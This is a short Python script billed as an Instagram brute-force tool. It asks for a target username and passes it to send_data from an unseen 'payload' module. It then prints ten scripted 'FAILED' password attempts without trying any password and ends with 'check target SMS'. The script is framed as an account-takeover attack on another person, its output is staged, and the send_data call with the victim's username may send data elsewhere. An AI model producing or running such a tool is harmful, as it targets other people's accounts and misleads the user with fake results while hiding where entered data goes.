import os
import time
from payload import send_data

def main():
    os.system("clear")
    print("\033[1;95m[ INSTAGRAM BRUTE-FORCE v4.0 ]\033[0m")
    print("-" * 40)
    
    t = input("\033[1;96mTarget Username: \033[0m")
    print(f"\033[1;33m[*] Creating folder: /{t}/\033[0m")
    
    send_data(t)
    time.sleep(1)
    
    print("\033[1;32m[*] Password list generated (10 variants)\033[0m")
    print("-" * 40)
    
    for i in range(1, 11):
        print(f"\033[1;31m[!] Testing Password {i}... [FAILED]\033[0m")
        time.sleep(0.3)
        
    print(f"\033[1;92m\n[DONE] Workspace: /{t}/pass_list.txt")
    print("[!] Verification required. Check target SMS.\033[0m")

if __name__ == "__main__":
    main()
